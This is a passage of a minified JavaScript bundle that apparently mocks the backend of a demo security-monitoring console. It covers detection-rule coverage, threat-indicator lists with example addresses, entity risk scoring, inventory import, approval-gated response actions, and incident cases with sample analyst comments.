0&&da.has(e.service),pa=e=>({product:`windows`,category:e}),ma=e=>({product:`linux`,service:e}),ha={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:pa(`process_creation`),rules:1368},{logsource:pa(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:pa(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:pa(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting:9,techniques:0,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{product:`m365`,service:`audit`},rules:9}]},{feed:`windows_channels`,rules:212,waiting:6,techniques:0,arrives:!0,machines:{sending:2,without:0},missing:[`applocker`,`dns-server`,`ldap`,`openssh`].map((e,t)=>({logsource:{product:`windows`,service:e},rules:t<2?2:1}))},{feed:`linux_logs`,rules:36,waiting:3,techniques:0,arrives:!0,machines:{sending:5,without:0},missing:[...da].map(e=>({logsource:ma(e),rules:1}))},{feed:`web_access`,rules:91,waiting:0,techniques:0,arrives:!0,machines:{sending:1,without:0},missing:[]}],unknown:0},ga=864e5,z=e=>new Date(Date.now()+e*ga).toISOString(),_a=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,va,ya=10,ba=(e,t,n=null)=>({kind:e,value:t,note:n,link:n===null?null:`https://lists.example/${encodeURIComponent(t)}`,addedAt:z(-3),expiresAt:null});function xa(e){let t=t=>e.filter(e=>e.kind===t).length;return{address:t(`address`),domain:t(`domain`),file:t(`file`),expired:0}}var Sa=(e,t,n,r)=>({has:n,list:{id:_a(e),name:t,origin:null,terms:null,enabled:!0,days:null,goodUntil:null,counts:xa(n),createdBy:k,createdAt:z(-40),broughtBy:k,broughtAt:z(-3),matches:0,lastMatchAt:null,lookBack:{state:`done`,from:z(-30),to:z(-3),doneFrom:z(-30),events:41212,found:0},...r}}),Ca=()=>[Sa(1,`Bots que prueban contraseñas`,[ba(`address`,`203.0.113.0/24`,Zr(`Botnet Sirena`,`<b>vieja</b>`)),ba(`address`,`198.51.100.77`,`Escáner`),ba(`domain`,`pagos-seguros.example`,`Phishing`),ba(`file`,`44d88612fea8a8f36de82e1278abb02f`)],{origin:`https://lists.example/bots`,terms:`CC0`,days:7,goodUntil:z(4),matches:212,lastMatchAt:z(-.01)}),Sa(2,`Lista del año pasado`,[ba(`domain`,`viejo.example`)],{days:30,broughtAt:z(-50),goodUntil:z(-20)}),Sa(3,`De un foro`,[ba(`address`,`192.0.2.10`)],{matches:1e4,lastMatchAt:z(-.5),lookBack:{state:`too-many`,from:z(-30),to:z(-1),doneFrom:z(-2),events:90111,found:1e4}})],wa=()=>va??=Ca(),Ta=(e,t)=>t.endsWith(`.0/24`)&&e.startsWith(t.slice(0,-4));function Ea(e){return[...new Set(e)].flatMap(e=>wa().filter(({list:e})=>e.enabled&&(e.goodUntil??z(1))>z(0)).flatMap(({list:{id:t,name:n},has:r})=>r.filter(({kind:t,value:n})=>t===`address`&&(n===e||Ta(e,n))).map(r=>({...r,seen:e,list:{id:t,name:n}}))))}function Da(e){let t=new Map,n=new Map;return e.split(`
`).forEach((e,r)=>{let[i=``,...a]=e.trim().split(/[\s,;]+/);if(i===``||i.startsWith(`#`))return;let o=/^[0-9a-f]{32}(?:[0-9a-f]{8}|[0-9a-f]{32})?$/i.test(i)?`file`:/^\d+\.\d+\.\d+\.\d+(?:\/\d+)?$/.test(i)?`address`:/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/i.test(i)?`domain`:void 0,s=i.includes(`://`)?`url`:o===void 0?`unknown`:/^(?:10|127|192\.168)\./.test(i)?`not-public`:/\/[0-7]$/.test(i)?`wide`:void 0;if(o!==void 0&&s===void 0){t.set(`${o} ${i}`,ba(o,i.toLowerCase(),a.join(` `)||null));return}let c=n.get(s??`unknown`)??{code:s??`unknown`,lines:0,examples:[]};c.lines+=1,c.examples.length<5&&c.examples.push({line:r+1,value:i}),n.set(c.code,c)}),{has:[...t.values()],problems:[...n.values()]}}function Oa(){let e=e=>{let t=_.safeParse(e);return t.success?wa().find(({list:e})=>e.id===t.data.id):void 0},t=()=>T(404,`There is no such list`),n=(e,t)=>wa().some(n=>n!==t&&n.list.name.toLowerCase()===e.toLowerCase());return[v.get(`/api/events/values`,({request:e})=>{let t=new URL(e.url).searchParams;if(t.get(`fields`)!==Se.value)return;let n=wa().find(({list:e})=>t.get(`q`)===Xt(e.name)),r=n?.list.matches??0,i=(n?.has??[]).slice(0,3).flatMap(({value:e},t,{length:n})=>{let i=t===n-1?r:Math.ceil(r*.9);return r-=i,i===0?[]:[{value:e,events:i}]});return y.json({events:n?.list.matches??0,complete:!0,fields:[{field:Se.value,events:n?.list.matches??0,different:i.length,values:i}]})}),v.get(`/api/indicators/lists`,()=>y.json({items:wa().map(({list:e})=>e).sort((e,t)=>e.name.localeCompare(t.name))})),v.post(`/api/indicators/lists`,async({request:e})=>{let t=Ce.safeParse(await O(e));if(!t.success)return E(t.error);if(n(t.data.name))return T(409,`Another list has that name`);ya+=1;let r=Sa(ya,t.data.name,[],{...t.data,createdAt:z(0),broughtAt:z(0),lookBack:null});return wa().push(r),L({actor:M(),action:`indicators.create`,target:r.list.name,details:{id:r.list.id}}),y.json(r.list,{status:201})}),v.patch(`/api/indicators/lists/:id`,async({params:r,request:i})=>{let a=e(r);if(a===void 0)return t();let o=f.safeParse(await O(i));if(!o.success)return E(o.error);if(o.data.name!==void 0&&n(o.data.name,a))return T(409,`Another list has that name`);let s=Object.fromEntries(Object.entries(o.data).filter(([,e])=>e!==void 0));return a.list={...a.list,...s},L({actor:M(),action:`indicators.update`,target:a.list.name,details:{id:a.list.id,...s}}),y.json(a.list)}),v.delete(`/api/indicators/lists/:id`,({params:n})=>{let r=e(n);return r===void 0?t():(va=wa().filter(e=>e!==r),L({actor:M(),action:`indicators.delete`,target:r.list.name,details:{id:r.list.id}}),new y(null,{status:204}))}),v.post(`/api/indicators/lists/:id/file`,async({params:n,request:r})=>{let i=e(n);if(i===void 0)return t();let a=l.safeParse(D(r));if(!a.success)return E(a.error);let{has:o,problems:s}=Da(await r.text()),c=new Set(i.has.map(({kind:e,value:t})=>`${e} ${t}`)),u=new Set(o.map(({kind:e,value:t})=>`${e} ${t}`)),d=a.data.mode===`add`?i.has.filter(({kind:e,value:t})=>!u.has(`${e} ${t}`)):[],{expired:f,...p}=xa(o),m=a.data.apply===`true`&&o.length>0,h={found:p,added:[...u].filter(e=>!c.has(e)).length,removed:a.data.mode===`add`?0:[...c].filter(e=>!u.has(e)).length,problems:s,applied:m};return m&&(i.has=[...d,...o],i.list={...i.list,counts:xa(i.has),broughtAt:z(0),goodUntil:i.list.days===null?null:z(i.list.days),lookBack:{state:`done`,from:z(-30),to:z(0),doneFrom:z(-30),events:41212,found:0}},L({actor:M(),action:`indicators.import`,target:i.list.name,details:{id:i.list.id,added:h.added}})),y.json(h)}),v.get(`/api/indicators/lists/:id/indicators`,({params:n,request:i})=>{let a=e(n);if(a===void 0)return t();let o=r.safeParse(D(i));if(!o.success)return E(o.error);let{q:s=``,kind:c,offset:l,limit:u}=o.data,d=a.has.filter(e=>e.value.startsWith(s.toLowerCase())&&(c===void 0||e.kind===c));return y.json({items:d.slice(l,l+u),total:d.length})})]}var ka=864e5,Aa=new Map([[`host db-01`,{name:`db-01`,importance:`critical`,owner:`Lucía Rojas`,note:Zr(`Clientes y ventas`,w.img)}],[`host web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),ja={name:`Ámbar (demo)`,url:null,builtAt:null},Ma=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function Na(e){let t=Ma.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var B=(e,t)=>`${e} ${t.toLowerCase()}`;function Pa({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!Ve(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var Fa=(e,t)=>ht.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*ka)?.share??0;function Ia(e,t,n,r){let i=B(t,n);return e.alerts.filter(e=>e.status!==`closed`&&Fa(e,r)>0&&Pa(e).some(e=>B(e.kind,e.name)===i))}function La(e,t){let n=new Map;for(let r of e){let e=Ge[r.level]*Fa(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var Ra=({outcome:e,source:t})=>e===`success`&&t!==`nginx_access`;function za(e,t,n){let r=B(t,n),i=e.events.filter(e=>t===`host`?B(`host`,e.host)===r:t===`user`&&e.user!==void 0&&Ra(e)&&B(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function Ba(e,t,n,r=Date.now()){let i=Ia(e,t,n,r),a=La(i,r),o=Aa.get(B(t,n)),s=za(e,t,n),c=o?.importance??`normal`,l=a.reduce((e,{points:t})=>e+t,0),u=Math.round(l*Tt[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:u,risk:At(u),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?Na(n):null}}function Va(e,t){let n=[...new Map(Pa(t).map(e=>[B(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>Ba(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?ja:null}}function Ha(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of Aa)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&Ra(n)&&r(n.user);for(let n of e.alerts)for(let e of Pa(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!Ve(e)).map(n=>Ba(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var Ua={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},Wa=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),Ga=e=>Ua[Wa(e)]??Wa(e);function Ka(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(Wa(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=Ga(n),d=o.trim()===``?`normal`:Ga(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in Tt?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function qa(e){return[v.get(`/api/entities`,({request:t})=>{let n=lt.safeParse(D(t));if(!n.success)return E(n.error);let{kind:r,q:i,show:a,offset:o,limit:s}=n.data,c=e(),l={host:Ha(c,`host`),user:Ha(c,`user`),address:Ha(c,`address`)},u=l[r].filter(({points:e,name:t,owner:n,note:r})=>(a===`all`||e>0)&&(!i||`${t} ${n??``} ${r??``}`.toLowerCase().includes(i.toLowerCase()))),d=e=>l[e].filter(({points:e})=>e>0).length,f={items:u.slice(o,o+s),total:u.length,atRisk:{host:d(`host`),user:d(`user`),address:d(`address`)},full:null,countries:r===`address`?ja:null};return y.json(f)}),v.get(`/api/entities/:kind/:name`,({params:t})=>{let n=Xe.safeParse(t);if(!n.success)return E(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=Ia(e(),r,i,a),s=Ba(e(),r,i,a),c={entity:s,reasons:La(o,a),alerts:o.slice(0,100),countries:s.address?.country?ja:null,threats:r===`address`?Ea([i]):[]};return y.json(c)}),v.patch(`/api/entities/:kind/:name`,async({params:t,request:n})=>{let r=Xe.safeParse(t);if(!r.success)return E(r.error);let i=vt.safeParse(await O(n));if(!i.success)return E(i.error);let{kind:a,name:o}=r.data;if(a===`user`&&Ve(o))return T(400,`Invalid path`);let s=B(a,o),c=Aa.get(s)??{name:o,importance:`normal`,owner:null,note:null},{importance:l=c.importance,owner:u=c.owner,note:d=c.note}=i.data;return l===`normal`&&u===null&&d===null?Aa.delete(s):Aa.set(s,{name:c.name,importance:l,owner:u,note:d}),L({actor:M(),action:`entity.update`,target:o,details:{kind:a,importance:l,owner:u,note:d}}),y.json(Ba(e(),a,o))}),v.get(`/api/inventory`,()=>{let e=[...Aa].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new y([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),v.post(`/api/inventory`,async({request:e})=>{let t=et.safeParse(await O(e));if(!t.success)return E(t.error);let{found:n,problems:r}=Ka(t.data.text),i=n.map(({kind:e,name:t})=>Aa.get(B(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)Aa.set(B(e,t.name),t);L({actor:M(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return y.json(c)})]}var Ja=e=>new Date(Date.now()-e*24*60*60*1e3).toISOString(),Ya=`01930f6e-8a4b-7c2d-9e1f-ac7100000001`,Xa=()=>[{id:Ya,name:`Block an address`,description:`The firewall drops what comes from it for a day, and then lets it in again.`,target:`address`,approvers:`other`,enabled:!0,host:`firewall.example.org`,lastRun:{at:Ja(3),state:`done`},createdAt:Ja(40),updatedAt:Ja(40)},{id:`01930f6e-8a4b-7c2d-9e1f-ac7100000002`,name:`Disable a user`,description:`Closes the account in the directory and ends its sessions. Undo it there.`,target:`user`,approvers:`other`,enabled:!0,host:`directory.example.org`,lastRun:null,createdAt:Ja(40),updatedAt:Ja(12)}],Za=6e4,Qa=60*Za,$a=e=>`01930f6e-8a4b-7c2d-9e1f-ca5e${e.toString(16).padStart(8,`0`)}`,eo,to=0,no=null;function ro(){return to+=1,$a(to)}function V(e,t,n=M(),r=new Date){e.entries.push({id:ro(),at:r.toISOString(),by:n,action:t}),e.updatedAt=r.toISOString()}function io(e,t,n,r=new Date){let i={id:ro(),number:Math.max(0,...e.map(({number:e})=>e))+1,title:t,ownerId:null,openedAt:r.toISOString(),openedBy:n,end:null,updatedAt:r.toISOString(),alertIds:new Set,entries:[],tasks:[],runs:[]};return e.push(i),i}var ao=e=>({count:e.length,first:e.slice(0,20).map(({id:e,ruleTitle:t})=>({id:e,title:t}))}),oo=`203.0.113.77`,so=`10.20.9.5`;function co({alerts:e}){let t=[],n=ii.analyst,r=e=>Si().find(t=>t.username===e)?.id??null,i=t=>e.filter(({status:e,entities:n})=>e!==`new`&&n.ips.includes(t)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen)),a=(e,t)=>new Date(Date.parse(e?.firstSeen??new Date().toISOString())+t*Za),o=i(so),s=a(o[0],35),c=io(t,`Something is trying every page of web-02`,k,s);c.ownerId=r(k),c.alertIds=new Set(o.map(({id:e})=>e)),V(c,{kind:`opened`,alerts:o.length},k,s);let l={by:k,resolution:`false_positive`,summary:`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`};c.end={...l,at:a(o[0],110).toISOString()};let{by:u,...d}=l;V(c,{kind:`closed`,...d,alerts:0},u,a(o[0],110));let[f,p]=i(oo),m=io(t,`Somebody got into bastion-01 as deploy`,k,a(f,20));return m.ownerId=r(n),m.alertIds=new Set([f,p].flatMap(e=>e?.id??[])),V(m,{kind:`opened`,alerts:1},k,a(f,20)),V(m,{kind:`owner`,from:k,to:n},k,a(f,21)),V(m,{kind:`comment`,text:`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`},n,a(f,75)),p&&V(m,{kind:`added`,alerts:ao([p])},n,a(p,4)),V(m,{kind:`comment`,text:`The same address is on web-01 now. I am looking at what it left there.`},n,a(p,9)),lo(m,n,a(f,22),a(p,12)),t}function lo(e,t,n,r){let i=(e,r)=>({id:ro(),text:e,state:r===null?`open`:`done`,guide:null,index:null,addedAt:n.toISOString(),addedBy:t,endedAt:r?.at.toISOString()??null,endedBy:r===null?null:t,note:r?.note??null});e.tasks=[i(`Change the keys of deploy on every server that has them`,{at:r,note:`It had one on six servers. All of them are new.`}),i(`Look for the same address in the other servers, a week back`,null)];let[a]=Xa().filter(({id:e})=>e===Ya);if(a===void 0)return;let{id:o,name:s,description:c,host:l,approvers:u}=a,d={id:ro(),action:{id:o,name:s,description:c,host:l,approvers:u},target:{kind:`address`,name:oo},reason:`It guessed the password of deploy, and hours later it came back through the web.`,state:`waiting`,askedAt:new Date(Date.now()-6*Za).toISOString(),askedBy:t,expiresAt:new Date(Date.now()-6*Za+24*Qa).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null};e.runs=[d];let{target:f,reason:p}=d;V(e,{kind:`asked`,run:d.id,action:s,target:f,reason:p},t,new Date(d.askedAt))}var H=e=>eo??=co(e),uo=({id:e,number:t,title:n,end:r})=>({id:e,number:t,title:n,state:r===null?`open`:`closed`});function fo(e,t){let n=H(e).find(({alertIds:e})=>e.has(t));return n===void 0?null:uo(n)}var po=(e,{alertIds:t})=>e.alerts.filter(({id:e})=>t.has(e)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen));function mo(e,t){let n=po(e,t),r=n.map(({createdAt:e})=>e).toSorted();return{...uo(t),level:n.toSorted((e,t)=>qt(t.level)-qt(e.level))[0]?.level??null,owner:Si(!0).find(({id:e})=>e===t.ownerId)??null,alerts:n.length,openAlerts:n.filter(({status:e})=>e!==`closed`).length,firstAlertAt:r[0]??null,openedAt:t.openedAt,openedBy:t.openedBy,closedAt:t.end?.at??null,closedBy:t.end?.by??null,resolution:t.end?.resolution??null,summary:t.end?.summary??null,waitingActions:t.runs.filter(({state:e})=>e===`waiting`).length,updatedAt:t.updatedAt}}function ho(e,t){let n=({host:e,entities:{hosts:t,users:n,ips:r}})=>[...[e??[],t].flat().map(e=>`host ${e.toLowerCase()}`),...n.filter(e=>!Ve(e)).map(e=>`user ${e.toLowerCase()}`),...r.map(e=>`address ${e}`)],r=new Set(n(t)),i=24*Qa;return Date.parse(e.firstSeen)<=Date.parse(t.lastSeen)+i&&Date.parse(t.firstSeen)<=Date.parse(e.lastSeen)+i&&n(e).some(e=>r.has(e))}var go=(e,t)=>qt(t.level)-qt(e.level)||Date.parse(t.lastSeen)-Date.parse(e.lastSeen);function _o(e,t){let n=new Set(t.map(({id:e})=>e));return e.alerts.filter(({id:t,status:r})=>r!==`closed`&&!n.has(t)&&!fo(e,t)).filter(e=>t.some(t=>ho(e,t))).toSorted(go).slice(0,50)}var vo=1500;function yo(e){for(let t of e.runs){if(t.state!==`sending`||t.decidedAt===null)continue;let n=new Date(Date.parse(t.decidedAt)+vo);if(n.getTime()>Date.now())continue;t.state=`done`,t.endedAt=n.toISOString();let{id:r,action:i,target:a}=t;V(e,{kind:`ran`,run:r,action:i.name,target:a,state:`done`,error:null},`Ámbar`,n)}}function bo(e,t,n){let r=new Date().toISOString(),{id:i,action:a,target:o}=t;Object.assign(t,{state:`rejected`,decidedAt:r,decidedBy:M(),endedAt:r,note:n}),V(e,{kind:`rejected`,run:i,action:a.name,target:o,note:n})}function xo(e,t){let n=po(e,t);return yo(t),{case:mo(e,t),alerts:n,entries:t.entries,near:t.end===null?_o(e,n):[],tasks:t.tasks.map(({index:e,...t})=>t),runs:t.runs.map(t=>{let{kind:r,name:i}=t.target,{importance:a,owner:o,address:s}=Ba(e,r,i);return{...t,named:n.some(({host:e,entities:t})=>(r===`address`?t.ips:r===`user`?t.users:[e??[],t.hosts].flat()).includes(i)),about:{importance:a,owner:o,address:s},signedIn:i===`192.0.2.10`?{people:2,lastAt:new Date().toISOString()}:null}}),writer:no}}var So=(e,t)=>H(e).find(e=>e.id===t),Co=e=>H(e).map(t=>mo(e,t));function wo(e,t){let n=H(e).find(e=>e.id===t);return n&&xo(e,n)}var U=(e,t=e)=>T(409,`Conflict`,`The case cannot be changed so`,[{path:e,message:t}]),To=()=>T(404,`Not Found`,`Case not found`),W=()=>T(401,`Unauthorized`,`Sign in to continue`);function Eo(e,t,n){let r=H(e).filter(e=>e!==t&&n.some(t=>e.alertIds.has(t)));if(r.length>0)return U(`in-other-case`,r.map(({number:e})=>e).join(`, `));let i=e.alerts.filter(({id:e})=>n.includes(e)&&!t.alertIds.has(e));if(t.alertIds.size+i.length>500)return U(`too-many-alerts`);for(let e of i)t.alertIds.add(e.id),e.status===`new`&&(e.status=`acknowledged`);return i}var Do=e=>{let t=e.toSorted((e,t)=>e-t),n=Math.floor(t.length/2);return t.length===0?null:t.length%2==1?t[n]??null:((t[n-1]??0)+(t[n]??0))/2};function Oo(e){return async function(t,n,{schema:r,action:i,needs:a},o){if(!j())return W();let s=_.safeParse(t);if(!s.success)return E(s.error);let c=r.safeParse(await O(n));if(!c.success)return E(c.error);let l=e(),u=H(l).find(({id:e})=>e===s.data.id);if(u===void 0)return To();if(a!==void 0&&uo(u).state!==a)return U(a===`open`?`closed`:`not-closed`);let d=u.entries.length,f=await o(u,c.data,l);if(f)return f;if(u.entries.length>d){let{number:e}=u;L({actor:M(),action:i,target:u.id,details:{number:e}})}return y.json(xo(l,u))}}function ko(t){let n=Oo(t);return[v.get(`/api/cases`,({request:e})=>{if(!j())return W();let n=Ue.safeParse(D(e));if(!n.success)return E(n.error);let{state:r,owner:i,q:a,cursor:o,limit:s}=n.data,c=t(),l=i===`me`?xi()?.id:i===`nobody`?null:i,u=H(c).filter(e=>!r||r.includes(uo(e).state)).filter(e=>l===void 0||e.ownerId===l).filter(({title:e,number:t})=>(a?.toLowerCase().split(/\s+/)??[]).every(n=>e.toLowerCase().includes(n)||n.replace(`#`,``)===`${t}`)).filter(({number:e})=>o===void 0||e<Number(atob(o))).toSorted((e,t)=>t.number-e.number),d=u.slice(0,s),f=d.at(-1);return y.json({items:d.map(e=>mo(c,e)),nextCursor:u.length>s&&f?btoa(`${f.number}`).replace(/=+$/,``):null})}),v.post(`/api/cases`,async({request:e})=>{if(!j())return W();let n=Re.safeParse(await O(e));if(!n.success)return E(n.error);let r=t(),i=H(r),{title:a,alertIds:o,ownerId:s=xi()?.id??null}=n.data;if(s!==null&&!Si().some(({id:e})=>e===s))return U(`owner`);let c=io(i,a,M()),l=Eo(r,c,o);return l instanceof Response?(i.pop(),l):(c.ownerId=s,V(c,{kind:`opened`,alerts:l.length}),L({actor:M(),action:`case.open`,target:c.id,details:{number:c.number,title:a,alerts:l.length}}),y.json(xo(r,c),{status:201}))}),v.get(`/api/cases/people`,()=>j()?y.json({items:Si()}):W()),v.get(`/api/cases/times`,()=>{if(!j())return W();let e=t(),n=H(e).map(t=>mo(e,t)),r=({openedAt:e,firstAlertAt:t})=>Math.min(Date.parse(e),Date.parse(t??e)),i=(e,t)=>(Date.parse(t)-r(e))/1e3,a=n.filter(({state:e})=>e===`open`),o={days:30,opened:n.length,closed:n.length-a.length,open:a.length,withoutOwner:a.filter(({owner:e})=>e===null).length,toOpen:Do(n.map(e=>i(e,e.openedAt)).filter(e=>e>0)),toClose:Do(n.flatMap(e=>e.closedAt===null?[]:[i(e,e.closedAt)]))};return y.json(o)}),v.get(`/api/cases/near`,({request:n})=>{if(!j())return W();let r=e.safeParse(D(n));if(!r.success)return E(r.error);let i=t(),a=i.alerts.find(({id:e})=>e===r.data.alert);return a?y.json({alerts:_o(i,[a]),cases:H(i).filter(({end:e})=>e===null).filter(e=>po(i,e).some(e=>ho(a,e))).toReversed().slice(0,5).map(uo)}):T(404,`Not Found`,`Alert not found`)}),v.get(`/api/cases/loose-alerts`,({request:e})=>{if(!j())return W();let n=_t.safeParse(D(e));if(!n.success)return E(n.error);let r=n.data.about?.toLowerCase()??``,i=t(),a=i.alerts.filter(({id:e,status:t})=>t!==`closed`&&!fo(i,e)).filter(({host:e,entities:{hosts:t,users:n,ips:i}})=>[e??``,...t,...n,...i].some(e=>e.toLowerCase().includes(r))).toSorted(go).slice(0,50);return y.json({alerts:a})}),v.get(`/api/cases/:id`,({params:e})=>{if(!j())return W();let n=_.safeParse(e);if(!n.success)return E(n.error);let r=t(),i=H(r).find(({id:e})=>e===n.data.id);return i===void 0?To():y.json(xo(r,i))}),v.patch(`/api/cases/:id`,({params:e,request:t})=>n(e,t,{schema:rt,action:`case.update`,needs:`open`},(e,{title:t,ownerId:n})=>{let r=e=>Si(!0).find(t=>t.id===e)?.username??null;if(n&&!Si().some(({id:e})=>e===n))return U(`owner`);t!==void 0&&t!==e.title&&(V(e,{kind:`title`,from:e.title,to:t}),e.title=t),n!==void 0&&n!==e.ownerId&&(V(e,{kind:`owner`,from:r(e.ownerId),to:r(n)}),e.ownerId=n)})),v.post(`/api/cases/:id/alerts`,({params:e,request:t})=>n(e,t,{schema:ae,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=Eo(n,e,t);if(r instanceof Response)return r;r.length>0&&V(e,{kind:`added`,alerts:ao(r)})})),v.post(`/api/cases/:id/alerts/remove`,({params:e,request:t})=>n(e,t,{schema:ae,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=po(n,e).filter(({id:e})=>t.includes(e));for(let{id:t}of r)e.alertIds.delete(t);r.length>0&&V(e,{kind:`removed`,alerts:ao(r)})})),v.post(`/api/cases/:id/comments`,({params:e,request:t})=>n(e,t,{schema:Me,action:`case.comment`},(e,{text:t})=>{V(e,{kind:`comment`,text:t})})),v.post(`/api/cases/:id/close`,({params:e,request:t})=>n(e,t,{schema:Fe,action:`case.close`,needs:`open`},(e,{resolution:t,summary:n,seen:r},i)=>{let a=po(i,e),o=e.entries.findIndex(({id:e})=>e===r),s=e.entries.slice(o+1).some(({by:e})=>e!==M());if(r!==void 0&&s)return U(`something-new`);if(t===`mistake`&&a.length>0)return U(`has-alerts`,`it has alerts, so it ends as they do`);let c=a.filter(({status:e})=>e!==`closed`);for(let e of c)Object.assign(e,{status:`closed`,resolution:t,note:e.note??n});let l=new Date;for(let t of e.runs.filter(({state:e})=>e===`waiting`))bo(e,t,null);e.end={at:l.toISOString(),by:M(),resolution:t,summary:n},V(e,{kind:`closed`,resolution:t,summary:n,alerts:c.length},void 0,l)})),v.post(`/api/cases/:id/reopen`,({params:e,request:t})=>n(e,t,{schema:Vt(),action:`case.reopen`,needs:`closed`},e=>{e.end=null,V(e,{kind:`reopened`})})),v.get(`/api/cases/:id/summary`,({params:e,request:n})=>{if(!j())return W();let r=ot.safeParse(D(n));if(!r.success)return E(r.error);let i=H(t()).find(({id:t})=>t===e.id);return i===void 0||no===null?To():y.json(Ao(i,no,r.data.written===!0))}),v.post(`/api/cases/:id/summary`,({params:e,request:t})=>n(e,t,{schema:ct,action:`case.summary`},(e,{written:t,sha256:n,lang:r})=>{if(no===null)return To();if(n!==Ao(e,no,t).sha256)return U(`other-facts`);let{host:i,model:a}=no;V(e,{kind:`summary`,text:`Somebody guessed a password and got in.

The password was changed.`,lang:r,host:i,model:a})}))]}function Ao(e,t,n){let r=n?`\nIts title: «${e.title}»`:``;return{writer:t,instructions:`You write the summary of a security case.`,facts:`CASE ${e.number}${r}\nPERSON-1 did ${e.entries.length} things on HOST-1.`,labels:2,written:{words:n?e.title.split(` `).length:0,labels:0},sha256:`${n?`1`:`0`}${String(e.entries.length).padStart(63,`0`)}`}}var jo=6e4,Mo=`00000000-0000-4000-8000-00000000aaaa`;function No(e=Date.now()){let t=t=>new 